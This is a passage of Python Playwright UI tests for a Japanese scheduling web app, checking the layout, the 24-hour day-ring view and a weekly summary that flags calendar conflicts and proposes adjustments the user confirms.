    def test_status_bar_band_on_scrolling_screens_only(self):
        """ホーム以外は、上のセーフエリアに地の上端の色の帯を固定し、スクロールした中身を時計・電池の表示の下に通さない。ホームには出さない（D-064 ③、CR-B04）"""
        page = self.clock_page(10, 0, size=(393, 852), safe=(59, 34))
        band = "() => { const s = getComputedStyle(document.body, '::before'); return [s.content, s.position, s.height, s.backgroundColor, s.zIndex]; }"
        self.assertEqual(page.evaluate(band)[0], "none")  # ホームは変えない
        top = page.evaluate("getComputedStyle(document.documentElement).getPropertyValue('--color-bg-top').trim()")
        for view in ("schedule", "tasks", "timer", "report", "settings", "system"):
            page.evaluate(f"location.hash = '#{view}'")
            page.wait_for_selector(f"#view-{view}", state="visible")
            content, position, height, bg, z = page.evaluate(band)
            self.assertEqual((content, position, height), ('""', "fixed", "59px"), view)
            self.assertEqual(bg, page.evaluate("(c) => { const d = document.createElement('i'); d.style.color = c; document.body.append(d); const v = getComputedStyle(d).color; d.remove(); return v; }", top), view)
            self.assertGreater(int(z), 1, view)  # 予定の貼り付く日付の見出し（z-index 1）より手前

    # いま出ている画面の、いちばん上にある文字・ボタン・印の上の端（立ち絵の場所は除く）
    TOPMOST = """() => { const v = [...document.querySelectorAll('.view')].find((e) => !e.hidden); let top = 9999;
      for (const e of v.querySelectorAll('*')) { if (e.closest('.portrait-layer, .stage, dialog, [hidden]') || getComputedStyle(e).visibility === 'hidden') continue;
        const text = [...e.childNodes].filter((n) => n.nodeType === 3 && n.textContent.trim());
        if (!text.length && e.tagName !== 'svg' && e.tagName !== 'BUTTON') continue;
        const r = document.createRange(); let b = e.getBoundingClientRect(); if (text.length && e.tagName !== 'BUTTON') { r.selectNodeContents(e); b = r.getBoundingClientRect(); }
        if (b.height) top = Math.min(top, b.top); }
      return top; }"""

    def test_contents_start_below_the_ios_edge_blur(self):
        """iOS 26 がホーム画面のアプリの上の端に付けるぼけ（時計の帯の下 35px ほど）に、どの画面の中身もかからない（D-272）。
        ほかの端末では何も変わらない。ぼけそのものは iPhone でしか出ないので、ここでは下げる量を入れて位置を確かめる"""
        css = (APP_DIR / "style.css").read_text(encoding="utf-8")
        rule = css[css.index("@supports (-webkit-touch-callout: none) and (animation-timeline: scroll()) {"):].split("\n}")[0]  # iPhone の iOS 26 だけ
        self.assertEqual(re.findall(r"@media ([^{]+) \{ :root \{ (--[\w-]+: \w+); \} \}", rule), [
            ("(display-mode: standalone) and (orientation: portrait)", "--edge-blur: 36px"),
            ("(display-mode: standalone) and (orientation: portrait) and (max-height: 44em)", "--size-day-ring: 250px")])
        self.assertLess(css.index("--size-day-ring: 260px"), css.index("--size-day-ring: 250px"))  # 後に書いたほうが効く
        still = "document.getAnimations().every((a) => a.animationName !== 'view-in')"  # 画面が入ってくる動きが終わるまで待つ（ホームには続く動きもある）
        for size, safe in (((393, 852), (59, 34)), ((375, 667), (20, 0))):
            page = self.clock_page(9, 0, size=size, safe=safe)
            self.assertEqual(page.evaluate("getComputedStyle(document.documentElement).getPropertyValue('--edge-blur').trim()"), "0px")
            page.evaluate("document.documentElement.style.setProperty('--edge-blur', '36px')")
            page.wait_for_function(still)
            self.assertLessEqual(page.evaluate("document.documentElement.scrollHeight - innerHeight"), 0, size)  # ホームはスクロールさせない（V4-02）
            titles = {}
            for view in ("home", "schedule", "tasks", "timer", "report", "summary", "settings", "set-kiinichi", "set-calls", "set-plan", "set-weekly", "system"):
                page.evaluate(f"location.hash = '#{view}'")
                page.wait_for_selector(f"#view-{view}", state="visible")
                page.wait_for_function(still)
                self.assertGreaterEqual(page.evaluate(self.TOPMOST), safe[0] + 35, (size, view))
                if view in ("schedule", "tasks", "timer", "report"):
                    titles[view] = page.evaluate("(v) => Math.round(document.querySelector(`#view-${v} h1 .label-en`).getBoundingClientRect().top)", view)
            self.assertEqual(len(set(titles.values())), 1, titles)  # タブを替えても題名の高さは同じ
            # 予定：一言が2行でも、一覧の1行目までタブの上に見える（D-264）
            page = self.clock_page(10, 0, "#schedule", size=size, safe=safe, init_script=self.DAY_TASKS)
            page.evaluate("(low) => { const s = document.documentElement.style; s.setProperty('--edge-blur', '36px'); if (low) s.setProperty('--size-day-ring', '250px'); document.getElementById('schedule-say-line').innerHTML = '次の予定の時間だけ、<br>先に確かめておいてくれ。'; }", size[1] <= 704)
            page.wait_for_selector("#day-ring svg", state="visible")
            row, tab = page.evaluate("() => [document.querySelector('#schedule-days .schedule-row .schedule-title').getBoundingClientRect().bottom, document.querySelector('.tabbar').getBoundingClientRect().top]")
            self.assertLess(row, tab, size)

    def test_schedule_day_view_is_default_with_day_rows(self):
        """予定は「1日」が最初（リストはなくした。D-109）。輪の下にその日の行。‹ › で日を動かす"""
        page = self.schedule_page(events=TEST_EVENTS)
        self.assertTrue(page.is_visible("#schedule-day-view"))
        self.assertTrue(page.is_hidden("#schedule-month-view"))
        self.assertEqual(page.eval_on_selector_all("#view-schedule .schedule-modes:not(.portrait-modes):not(.tone-modes) button", "els => els.map((e) => e.textContent)")[:2], ["1日", "月"])
        self.assertEqual(page.query_selector_all("#schedule-mode-list"), [])
        self.assertEqual(page.text_content("#day-title"), "11/9(月)")  # 「今日」はボタンの見た目で示す（D-133）
        self.assertEqual([page.get_attribute("#day-today", "aria-pressed"), page.get_attribute("#day-today", "aria-current")], ["true", "date"])
        today = self.schedule_rows(page, "2026-11-09")
        self.assertEqual(len(today), 8)
        self.assertEqual(today[0], ["07:00", "起床", True, False, None])
        self.assertEqual(today[1], ["07:30", "朝食", True, False, None])  # 生活の時刻は設定の「毎日の時刻」（D-048）
        self.assertEqual(today[3], ["12:00", "昼食", False, True, "次 ・ あと2時間"])
        self.assertEqual(len(page.query_selector_all("#schedule-days .schedule-row.next")), 1)
        # 予定のある日：終日が先、次に毎日の時刻（開いた中身）、あとは時刻のある予定
        sat = [r[:2] for r in self.schedule_rows(page, "2026-11-14")]
        self.assertEqual(sat[0], ["終日", "部屋の片づけ"])
        self.assertEqual(sat[2], ["07:30", "朝食"])
        self.assertEqual(sat[-2:], [["10:00", "買い出し"], ["19:00", "友人と夕食"]])
        self.assertNotIn("仕事開始", [r[1] for r in sat])  # 休日（土日）は仕事の時刻なし
        self.assertIn(["19:00", "友人と夕食"], sat)
        self.assertNotIn("仮", page.text_content("#view-schedule h1"))  # 「仮」の印は外した（D-164）
        page.click("#day-today")
        page.click("#day-next")
        self.assertEqual(page.text_content("#day-title"), "11/10(火)")
        self.assertEqual([page.get_attribute("#day-today", "aria-pressed"), page.get_attribute("#day-today", "aria-current")], ["false", None])
        page.click("#day-prev")
        page.click("#day-prev")
        self.assertEqual(page.text_content("#day-title"), "11/8(日)")
        # ホームの「次の予定」と同じ予定を指している
        page.evaluate("location.hash = '#home'")
        self.assertIn("昼食", page.text_content("#next-event"))
    def test_schedule_next_moves_as_time_passes(self):
        page = self.schedule_page(hour=11, minute=59)
        self.assertEqual(self.schedule_rows(page, "2026-11-09")[3][4], "次 ・ あと1分")
        page.clock.run_for(62_000)  # 12:00 を過ぎる
        today = self.schedule_rows(page, "2026-11-09")
        self.assertEqual(today[3][2:], [True, False, None])
        self.assertEqual(today[4], ["18:30", "仕事終わり", False, True, "次 ・ あと6時間30分"])

    def test_schedule_after_last_event_marks_tomorrow_first(self):
        page = self.schedule_page(hour=23, minute=45)
        self.assertTrue(all(r[2] for r in self.schedule_rows(page, "2026-11-09")))
        self.assertEqual(self.schedule_rows(page, "2026-11-10")[0], ["07:00", "起床", False, True, "次 ・ あと7時間15分"])

    def test_schedule_day_without_events_and_all_empty(self):
        page = self.schedule_page(events=TEST_EVENTS)
        # 1日だけ予定がない：その日は「予定なし」
        page.evaluate("""() => { const orig = SampleData.eventsOn;
          SampleData.eventsOn = (d) => d.getDate() === 11 ? [] : orig(d); Schedule.refresh(); }""")
        self.show_day(page, "2026-11-11")
        self.assertEqual(page.text_content("#schedule-days .schedule-day[data-date='2026-11-11'] .schedule-row"), "予定なし")
        self.assertEqual(page.text_content("#schedule-say-line"), "今日は何も入っていない。先の分だけ見ておけ。")
        # 8日とも予定がない：空のときの一言（同じ面に出す）
        page.evaluate("SampleData.eventsOn = () => []; Schedule.refresh()")
        page.wait_for_function("document.getElementById('schedule-say-line').textContent === '予定は入っていない。好きに使えばいい。'", timeout=3_000)
        self.assertTrue(page.is_visible("#schedule-say"))
        self.assertEqual(len(page.query_selector_all("#schedule-days .schedule-row.none")), 1)
    # ---------- 週次サマリー（D-102） ----------
    # 2026年11月の予定を、アプリの予定（db.events。D-165）として入れ直す（前に入れた分は消す）
    SUMMARY_EVENTS = """(evs) => { const p = (n) => String(n).padStart(2, '0');
      Calendar.restore({ events: null, series: null });
      for (const [d, h1, m1, h2, m2, title] of evs) Calendar.add({ title, allDay: false, date: `2026-11-${p(d)}`, start: `${p(h1)}:${p(m1)}`, end: `${p(h2)}:${p(m2)}` }); }"""

    def test_summary_finds_problems_next_week(self):
        """来週の予定の気になる点（D-102）：重なり・予定の間の短さ・毎日の時刻との重なり・就寝より遅い・休憩をはさめない続き"""
        page = self.clock_page(10, 0, "#summary")  # 2026-11-09（月）。来週は 11/16〜11/22
        page.wait_for_selector("#view-summary", state="visible")
        self.assertIn("11/16(月)〜11/22(日)", page.text_content("#summary-next-title"))
        self.assertEqual(page.query_selector("#summary-no-calendar"), None)  # Google カレンダーをつなぐ案内はもうない（D-164）
        page.evaluate(self.SUMMARY_EVENTS, [
            [16, 10, 0, 11, 0, "会議A"], [16, 10, 30, 11, 30, "会議B"],          # 重なり30分
            [17, 14, 0, 15, 0, "面談"], [17, 15, 5, 16, 0, "外出"],              # 間が5分
            [18, 11, 30, 13, 0, "昼の打ち合わせ"],                                # 昼食 12:00 と重なる
            [19, 22, 0, 23, 59, "夜の作業"],                                      # 就寝 23:30 より遅い・入浴 22:30 と重なる
            [20, 13, 0, 14, 0, "作業1"], [20, 14, 10, 15, 30, "作業2"],          # 13:00〜15:30 休憩をはさめない（10分の間はつなぐ）
            [21, 10, 0, 11, 0, "買い物"],                                         # 土曜：問題なし
        ])
        page.evaluate("Summary.render()")
        texts = page.eval_on_selector_all("#summary-problems .summary-problem", "els => els.map((e) => [e.className.split(' ')[1], e.querySelector('.summary-problem-day').textContent, e.querySelector('.summary-problem-text').textContent])")
        kinds = [(k, d) for k, d, _ in texts]
        self.assertIn(("overlap", "11/16(月)"), kinds)
        self.assertIn(("gap", "11/17(火)"), kinds)
        self.assertIn(("routine", "11/18(水)"), kinds)
        self.assertIn(("break", "11/20(金)"), kinds)
        joined = "\n".join(t for _, _, t in texts)
        # キィニチが話しかける形（D-193。summary_problem。依頼人の話し方）。日付・予定名・時刻は残す
        self.assertIn("「会議A」（10:00〜11:00）と「会議B」（10:30〜11:30）が30分重なっている。どちらを優先するか、先に決めておいてくれ。", joined)
        self.assertIn("「面談」のあと、「外出」まで5分しかない。", joined)
        self.assertIn("「昼の打ち合わせ」（11:30〜13:00）が昼食の12:00と重なる。前か後で、何か口に入れておけ。", joined)
        self.assertIn("就寝の23:30より遅くまである", joined)
        self.assertIn("入浴の22:30と重なる", joined)
        self.assertIn("13:00〜15:30の2時間30分、予定が続いて休む隙がない。", joined)
        self.assertEqual(page.eval_on_selector_all("#summary-problems .summary-problem-impact", "els => els.length"), 0)  # 影響の文はセリフの中に入れた
        self.assertTrue(page.is_visible("#view-summary .summary-say .nameplate"))
        # セリフがなければ今までの文（見つける決まりは同じ。D-193）
        page.evaluate("() => { window.__sp = dialogue.summary_problem; delete dialogue.summary_problem; Summary.render(); }")
        joined = page.text_content("#summary-problems")
        self.assertIn("「会議A」（10:00〜11:00）と「会議B」（10:30〜11:30）が30分重なっています", joined)
        self.assertIn("「面談」が終わってから「外出」まで5分しかありません", joined)
        self.assertIn("昼食の時刻（12:00）と重なっています", joined)
        self.assertIn("就寝の時刻（23:30）より遅くまであります", joined)
        self.assertIn("入浴の時刻（22:30）と重なっています", joined)
        self.assertIn("13:00〜15:30の2時間30分、休憩をはさむ空きがありません", joined)
        page.evaluate("() => { dialogue.summary_problem = window.__sp; Summary.render(); }")
        self.assertNotIn("11/21(土)", [d for _, d, _ in texts])
        self.assertEqual(page.text_content("#summary-problems-count"), str(len(texts)))
        # 1日1行。押すと中身が開く
        rows = page.eval_on_selector_all("#summary-next .summary-day", "els => els.map((e) => e.dataset.date)")
        self.assertEqual(rows, page.evaluate("[16, 17, 18, 19, 20, 21, 22].map((d) => '2026-11-' + d).filter((k) => Calendar.eventsOn(parseDay(k)).length)"))  # 予定のない日は最後の1行（D-265）
        info = page.text_content("#summary-next .summary-day[data-date='2026-11-21'] .summary-day-info")
        self.assertEqual(info, "予定1件")  # 空き時間は出さない（D-107）
        page.click("#summary-next .summary-day[data-date='2026-11-16'] .summary-day-btn")
        items = page.eval_on_selector_all("#summary-next .summary-day[data-date='2026-11-16'] .summary-item", "els => els.map((e) => e.textContent)")
        self.assertEqual(items[0], "起床・食事など（平日）：起床 07:00 〜 就寝 23:30")
        self.assertIn("10:00〜11:00　会議A", items)
        # 予定がなければ、気になる所はないと言う
        page.evaluate(self.SUMMARY_EVENTS, [])
        page.evaluate("Summary.render()")
        self.assertEqual(page.text_content("#summary-problems"), "来週の予定に、気になる所はない。")

    def test_summary_gathers_empty_days_in_one_line(self):
        """来週の予定（D-265）：予定・タスク・気になる点のどれもない日は行を作らず、最後の1行にまとめる（押しても開かない）。7日とも何もなければ「来週は予定なし」だけ"""
        tasks = json.dumps(json.dumps([{"id": "t", "title": "申請書", "due": "2026-11-19", "done": False, "createdAt": 1}]))
        page = self.clock_page(10, 0, "#summary", size=(375, 667), init_script=f"localStorage.setItem('db.tasks', {tasks});")
        page.wait_for_selector("#view-summary", state="visible")
        lines = lambda: page.eval_on_selector_all("#summary-next > li", "els => els.map((e) => e.dataset.date || e.textContent)")
        page.evaluate(self.SUMMARY_EVENTS, [[16, 10, 0, 11, 0, "会議"], [21, 13, 0, 14, 0, "美容院"]])
        page.evaluate("Summary.render()")
        self.assertEqual(lines(), ["2026-11-16", "2026-11-19", "2026-11-21", "11/17(火)・11/18(水)・11/20(金)・11/22(日) は予定なし"])
        self.assertEqual(page.locator("#summary-next .summary-none :is(button, a)").count(), 0)
        page.click("#summary-next .summary-none")
        self.assertEqual([len(lines()), page.locator("#summary-next .summary-item").count()], [4, 0])
        # 折り返しても、日付の途中では切れない
        self.assertEqual(page.eval_on_selector_all("#summary-next .summary-none span", "els => els.map((e) => e.getClientRects().length)"), [1, 1, 1, 1])
        page.evaluate("localStorage.setItem('db.tasks', '[]')")
        page.evaluate(self.SUMMARY_EVENTS, [])
        page.evaluate("Summary.render()")
        self.assertEqual(lines(), ["来週は予定なし"])

    def test_summary_problems_spoken_by_kinich(self):
        """気になる点はキィニチの言い方（D-193）：話し方で変わる・描き直しても文が変わらない・「キィニチの一言」をオフにしても出す"""
        page = self.clock_page(10, 0, "#summary")
        page.wait_for_selector("#view-summary", state="visible")
        page.evaluate(self.SUMMARY_EVENTS, [[18, 11, 30, 13, 30, "美容院"]])
        page.evaluate("() => { dialogue.summary_problem.conditions.find((c) => c.id === 'meal').lines.push('二つ目の候補：{title}'); Summary.render(); }")
        first = page.text_content("#summary-problems .summary-problem-text")
        for _ in range(5):
            page.evaluate("Summary.render()")
            self.assertEqual(page.text_content("#summary-problems .summary-problem-text"), first)  # 案を押して描き直しても同じ文
        page.evaluate("() => { dialogue.summary_problem.conditions.find((c) => c.id === 'meal').lines.pop(); }")
        page.evaluate("() => { Prefs.set('tone', 'friend'); Summary.render(); }")
        self.assertEqual(page.text_content("#summary-problems .summary-problem-text"), "「美容院」（11:30〜13:30）、昼食の時間（12:00）にかぶってる。前か後に食っとけ。")
        self.assertEqual(page.text_content("#summary-problems .summary-problem-day"), "11/18(水)")
        page.evaluate("() => { Prefs.set('tone', 'sweet'); Summary.render(); }")
        self.assertIn("ちゃんと食べてくれ", page.text_content("#summary-problems .summary-problem-text"))
        self.assertTrue(page.is_visible("#summary-problems .summary-fix"))  # 案のボタンはそのまま
        page.evaluate("() => { Prefs.set('screenLines', false); applyScreenLines(); }")
        self.assertTrue(page.is_visible("#view-summary .summary-say"))
        self.assertTrue(page.is_hidden("#schedule-say"))

    def test_summary_fix_routine_conflict_with_approval(self):
        """調整案（D-103）：食事・入浴と重なる日は「この日だけ◯◯を（予定の終わり）にする」。選んで、確かめてから反映。取り消せる。予定は動かさない"""
        page = self.clock_page(10, 0, "#summary")
        page.wait_for_selector("#view-summary", state="visible")
        page.evaluate(self.SUMMARY_EVENTS, [[18, 11, 30, 12, 52, "昼の打ち合わせ"], [19, 22, 0, 23, 59, "夜の作業"]])
        page.evaluate("Summary.render()")
        fixes = page.eval_on_selector_all("#summary-problems .summary-fix", "els => els.map((e) => [e.textContent, e.dataset.fix])")
        self.assertEqual(fixes, [["案：この日だけ昼食を12:55にする", "2026-11-18|lunch|12:55"]])  # 入浴は就寝より後になるので案なし
        self.assertTrue(page.is_disabled("#summary-apply"))
        page.click("#summary-problems .summary-fix")
        self.assertEqual(page.get_attribute("#summary-problems .summary-fix", "aria-pressed"), "true")
        self.assertEqual(page.text_content("#summary-apply"), "選んだ案を反映する（1件）")
        # やめると何も変わらない
        page.click("#summary-apply")
        self.assertIn("11/18(水) 昼食 12:00 → 12:55", page.text_content("#confirm-text"))
        page.click("#confirm-cancel")
        self.assertEqual(page.evaluate("localStorage.getItem('db.routineOverrides')"), None)
        page.click("#summary-apply")
        page.click("#confirm-ok")
        page.wait_for_function("localStorage.getItem('db.routineOverrides') !== null", timeout=3_000)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routineOverrides')")), {"2026-11-18": {"lunch": "12:55"}})
        self.assertIn("1件を反映しました", page.text_content("#summary-toast"))
        texts = page.text_content("#summary-problems")
        self.assertNotIn("昼食の12:00", texts)  # ずらしたので重ならない
        self.assertTrue(page.is_hidden("#summary-apply"))
        page.click("#summary-toast .undo")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routineOverrides')") or "{}"), {})
        self.assertIn("昼食の12:00", page.text_content("#summary-problems"))

    def test_summary_task_load_and_move_proposal(self):
        """タスクの見込み（D-105・D-106）：1日の作業に使える時間の8割を超えたら気になる点。優先度の低いものを、期限までで空きの大きい日へ動かす案。
        反映するとやる日が変わり、取り消せる。期限までの合計が足りないときも出す"""
        tasks = [
            {"id": "a", "title": "企画書", "due": "2026-11-16", "estimate": 240, "priority": "high", "done": False, "createdAt": 1},
            {"id": "b", "title": "経費精算", "due": None, "plan": "2026-11-16", "estimate": 240, "priority": "low", "done": False, "createdAt": 2},
            {"id": "c", "title": "見積もり", "due": "2026-11-16", "estimate": 120, "priority": None, "done": False, "createdAt": 3},
            {"id": "d", "title": "見込みなし", "due": "2026-11-16", "done": False, "createdAt": 4},
        ]
        init = "localStorage.setItem('db.tasks', %s)" % json.dumps(json.dumps(tasks))
        page = self.clock_page(10, 0, "#summary", init_script=init)
        page.wait_for_selector("#view-summary", state="visible")
        page.evaluate(self.SUMMARY_EVENTS, [[16, 10, 0, 11, 0, "会議"]])  # 月曜：仕事 9:00〜18:30 の 9時間30分 − 1時間 ＝ 8時間30分
        page.evaluate("Summary.render()")
        self.assertEqual(page.text_content("#summary-next .summary-day[data-date='2026-11-16'] .summary-day-info"), "予定1件 ・ タスク4件")  # 空き時間・見込みの合計は出さない（D-107）
        probs = page.eval_on_selector_all("#summary-problems .summary-problem", "els => els.map((e) => [e.className.split(' ')[1], e.querySelector('.summary-problem-text').textContent])")
        load = [t for k, t in probs if k == "load"]
        self.assertEqual(load, ["作業に使える8時間30分に、タスクが10時間（3件）入っている。全部は厳しい。回せるものは回しておけ。"])  # D-193
        short = [t for k, t in probs if k == "short"]
        self.assertEqual(short, [])  # 11/16 が期限の見込みは 6時間で、使える時間の8割（6時間48分）に収まる
        fix = page.eval_on_selector("#summary-problems .summary-problem.load .summary-fix", "e => [e.textContent, e.dataset.fix]")
        self.assertEqual(fix, ["案：「経費精算」を11/17(火)にやる", "2026-11-17|task:b|2026-11-17"])  # 優先度の低いものを、空きのいちばん大きい日（期限なし）へ
        page.click("#summary-problems .summary-problem.load .summary-fix")
        page.click("#summary-apply")
        self.assertIn("「経費精算」のやる日 → 11/17(火)", page.text_content("#confirm-text"))
        page.click("#confirm-ok")
        page.wait_for_function("JSON.parse(localStorage.getItem('db.tasks')).find((t) => t.id === 'b').plan === '2026-11-17'", timeout=3_000)
        self.assertEqual(page.eval_on_selector_all("#summary-problems .summary-problem.load", "els => els.length"), 0)
        page.click("#summary-toast .undo")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[1]["plan"], "2026-11-16")
        # 期限までに足りない：月曜が期限の見込みを増やす
        page.evaluate("""() => { const l = JSON.parse(localStorage.getItem('db.tasks')); l[2].estimate = 240; localStorage.setItem('db.tasks', JSON.stringify(l)); Summary.render(); }""")
        short = page.eval_on_selector_all("#summary-problems .summary-problem.short .summary-problem-text", "els => els.map((e) => e.textContent)")
        self.assertEqual(short, ["11/16(月)が期限のタスクが8時間ある。それまでに使える時間は6時間48分だ。期限を延ばすか、後に回せるものを選んでおけ。"])  # D-193

    def test_blocks_change_triggers_sync(self):
        """輪に置いた時間を変えたら、スプレッドシートへの控えを送り直す合図（datachange）を出す（D-112）"""
        page = self.clock_page(10, 0)
        page.evaluate("window.__keys = []; addEventListener('datachange', (e) => window.__keys.push(e.detail))")
        page.evaluate("Blocks.put({ date: '2026-11-09', start: '14:00', end: '15:00', kind: 'free', title: '自由時間' })")
        self.assertEqual(page.evaluate("window.__keys"), ["db.blocks"])

    def test_wake_line_one_event_uses_its_own_line(self):
        """起きたときに添える予定の一言：予定が1件の日は calendar_today.one（2026-11-28 のセリフ集）。文がなければ some"""
        page = self.clock_page(7, 0)
        r = page.evaluate("""() => {
          const one = [{ at: new Date(2026, 10, 9, 10, 0), title: '面談', kind: 'event', allDay: false }];
          Calendar.eventsOn = () => one;
          const without = todayPlansLine(new Date(2026, 10, 9, 7, 0));
          dialogue.calendar_today.conditions.push({ id: 'one', lines: ['今日の予定は{first}だけだ。'] });
          const withOne = todayPlansLine(new Date(2026, 10, 9, 7, 0));
          Calendar.eventsOn = () => [...one, { ...one[0], title: '会議' }];
          return [without, withOne, todayPlansLine(new Date(2026, 10, 9, 7, 0))]; }""")
        self.assertIn("10:00の「面談」", r[0])
        self.assertEqual(r[1], "今日の予定は10:00の「面談」だけだ。")
        self.assertNotIn("だけだ", r[2])

    def test_summary_counts_held_time_as_busy(self):
        """輪に置いた自由時間・そのほか（D-112）は、作業に使える時間から引く（気になる点には数えない）"""
        page = self.clock_page(10, 0, "#summary")
        r = page.evaluate("""() => { const d = parseDay('2026-11-16'); const t = Routine.timesFor(d);
          const ms = (h, m) => new Date(2026, 10, 16, h, m).getTime();
          const a = Summary.analyze(d, [], t), b = Summary.analyze(d, [], t, [{ start: ms(13, 0), end: ms(15, 0) }]);
          return [a.cap / 60000, b.cap / 60000, b.problems.length]; }""")
        self.assertEqual(r, [570, 450, 0])

    def test_summary_review_and_entry(self):
        """ふりかえりの数字（D-102・D-150）と、ホームの入口（光る条件は test_summary_mark_only_while_unread）"""
        reports = {"2026-11-08": {"mood": "good", "done": "a", "savedAt": 1}, "2026-11-10": {"mood": "tired", "savedAt": 1}}
        records = {"2026-11-09": {"wake": {"time": "07:00", "at": 1}, "breakfast": {"skipped": True, "at": 1}},
                   "2026-11-10": {"wake": {"time": "07:05", "at": 1}}}
        weekly = {"2026-11-02": {"text": "先週はよく回した。", "at": 1}}
        init = ("localStorage.setItem('db.reports', %s); localStorage.setItem('db.records', %s); localStorage.setItem('db.weekly', %s)"
                % tuple(json.dumps(json.dumps(x)) for x in (reports, records, weekly)))
        page = self.clock_page(20, 0, day=10, init_script=init)  # 火曜の夜
        # 入口の印は折れ線（仮。D-267）。下のタブの「予定」と形で見分ける。線の太さはほかの印と同じ
        self.assertEqual(page.eval_on_selector_all("#summary-entry svg *", "els => els.map((e) => [e.tagName, e.getAttribute('d')])"), [["path", "M4 19h16"], ["path", "M5 15l4-4 3 3 6-6"], ["path", "M15 8h3v3"]])
        look = lambda sel: page.eval_on_selector(sel, "e => { const s = getComputedStyle(e); return [s.fill, s.strokeWidth, s.strokeLinecap, s.width, e.getAttribute('viewBox')]; }")
        self.assertEqual(look("#summary-entry svg"), look(".home-header a[data-view=settings] svg"))
        self.assertEqual(look("#summary-entry svg")[::2], ["none", "round", "0 0 24 24"])
        self.assertFalse(page.evaluate("document.getElementById('summary-entry').classList.contains('attention')"))
        page.click("#summary-entry")
        page.wait_for_selector("#view-summary", state="visible")
        facts = page.eval_on_selector_all("#summary-facts dt, #summary-facts dd", "els => els.map((e) => e.textContent)")
        self.assertEqual(facts, ["日報を書いた日", "1日", "完了したタスク", "0件"])  # 先週（週報と同じ週）の数。割合は出さない（P-11・D-150）
        moods = page.eval_on_selector_all("#summary-moods li", "els => els.map((e) => e.textContent)")
        self.assertEqual(moods, ["月—", "火—", "水—", "木—", "金—", "土—", "日元気"])
        self.assertEqual(page.text_content("#weekly-line"), "先週はよく回した。")  # 前の形の週報（1段落）も出す
        page.click("#view-summary .back")
        page.wait_for_selector("#view-home", state="visible")
        for day, hour in ((15, 17), (16, 9)):  # 日曜の夕方・月曜というだけでは光らせない（D-258）
            page = self.clock_page(hour, 0, day=day)
            self.assertFalse(page.evaluate("document.getElementById('summary-entry').classList.contains('attention')"))
        for size in ((393, 852), (375, 667)):
            page = self.clock_page(10, 0, "#summary", size=size)
            self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), size[0])

    def test_schedule_day_ring(self):
        """予定の「1日」（D-108）：24時間の輪に睡眠・仕事・食事と入浴・予定。前後の日へ動ける。空いている所を押すとその時刻で予定を足す。予定の弧は直す"""
        page = self.clock_page(9, 41, "#schedule", day=30)  # 2026-11-30（月）
        page.evaluate(self.SUMMARY_EVENTS, [[30, 10, 0, 11, 30, "定例会議"]])
        page.click("#schedule-mode-day")
        self.assertEqual(page.evaluate("localStorage.getItem('schedule.view')"), "day")
        self.assertTrue(page.is_visible("#schedule-day-view"))
        self.assertEqual(page.text_content("#day-title"), "11/30(月)")
        label = page.get_attribute("#day-ring svg", "aria-label")
        for part in ("睡眠 00:00〜07:00", "睡眠 23:30〜00:00", "仕事 09:00〜18:30", "朝食 07:30〜08:00", "入浴 22:30〜23:00", "定例会議 10:00〜11:30"):
            self.assertIn(part, label)
        self.assertEqual(page.text_content("#day-ring .ring-center"), "09:41")
        self.assertEqual(page.eval_on_selector_all("#day-ring .ring-now", "els => els.length"), 1)
        names = page.eval_on_selector_all("#day-ring .ring-name", "els => els.map((e) => e.textContent)")
        self.assertIn("定例会議", names)
        self.assertIn("仕事", names)
        # 名前はすべて横書きの札（D-133）：名前ごとに区間の色の札。内側の列と線（D-127）はない。中央に件数は出さない
        chips = page.eval_on_selector_all("#day-ring rect.ring-chip", "els => els.map((e) => [...e.classList].find((c) => /^c\\d$/.test(c)))")
        self.assertEqual(len(chips), len([n for n in names if n != "空き"]))
        self.assertTrue(all(chips), chips)
        self.assertEqual(page.query_selector_all("#day-ring .ring-name-in, #day-ring .ring-name-tick"), [])
        self.assertEqual(page.text_content("#day-ring .ring-sub"), "")
        self.assertEqual(names.count("睡眠"), 1)  # 朝と夜の睡眠は広いほうにだけ
        # 押す：輪の上の時刻の位置（0時が上、時計回り）
        tap = lambda hh, mm: page.evaluate("""([h, m]) => { const svg = document.querySelector('#day-ring svg'); const r = svg.getBoundingClientRect();
          const a = ((h * 60 + m) / 1440) * 2 * Math.PI - Math.PI / 2, rr = 114 / 320 * r.width;
          const x = r.left + r.width / 2 + rr * Math.cos(a), y = r.top + r.height / 2 + rr * Math.sin(a);
          svg.dispatchEvent(new MouseEvent('click', { clientX: x, clientY: y, bubbles: true })); }""", [hh, mm])
        tap(10, 45)  # 予定の弧 → 押すとすぐ今までの画面（D-129）
        self.assertTrue(page.is_visible("#event-form"))
        self.assertEqual(page.text_content("#event-form-title"), "予定を編集")
        page.click("#event-cancel")
        tap(16, 10)  # 仕事の時間 → 押すとすぐ何を入れるかを選ぶ（D-112・D-129）。16:00〜17:00
        self.assertTrue(page.is_visible("#slot"))
        self.assertEqual([page.input_value("#slot-start"), page.input_value("#slot-end")], ["16:00", "17:00"])
        page.click("#slot .slot-kinds [data-kind=event]")  # 予定 → 今までの「予定を追加」へ
        page.click("#slot-save")
        self.assertEqual(page.text_content("#event-form-title"), "予定を追加")
        self.assertEqual([page.input_value("#event-date"), page.input_value("#event-start"), page.input_value("#event-end")], ["2026-11-30", "16:00", "17:00"])
        page.click("#event-cancel")
        tap(9, 45)  # 次の予定（10:00）の手前まで
        self.assertEqual([page.input_value("#slot-start"), page.input_value("#slot-end")], ["09:30", "10:00"])
        page.click("#slot-cancel")
        tap(12, 10)  # 昼食 → その日だけ変える画面
        self.assertTrue(page.is_visible("#routine-day"))
        self.assertEqual(page.text_content("#routine-day-title"), "11/30(月)の昼食")
        page.click("#routine-day-close")
        # 次の日へ
        page.click("#day-next")
        self.assertEqual(page.text_content("#day-title"), "12/1(火)")
        self.assertEqual(page.text_content("#day-ring .ring-center"), "")  # 今日以外の日は中央に何も書かない（D-133）
        self.assertEqual(page.eval_on_selector_all("#day-ring .ring-now", "els => els.length"), 0)
        page.click("#day-today")
        self.assertEqual(page.text_content("#day-title"), "11/30(月)")
        for size in ((393, 852), (375, 667)):
            page.set_viewport_size({"width": size[0], "height": size[1]})
            self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), size[0])

    def test_ring_shows_free_time_as_hatched_gaps(self):
        """空き時間（D-122）：何も入っていない時間を斜線の弧で出す。2時間以上には「空き」"""
        page = self.clock_page(9, 41, "#schedule", day=30)
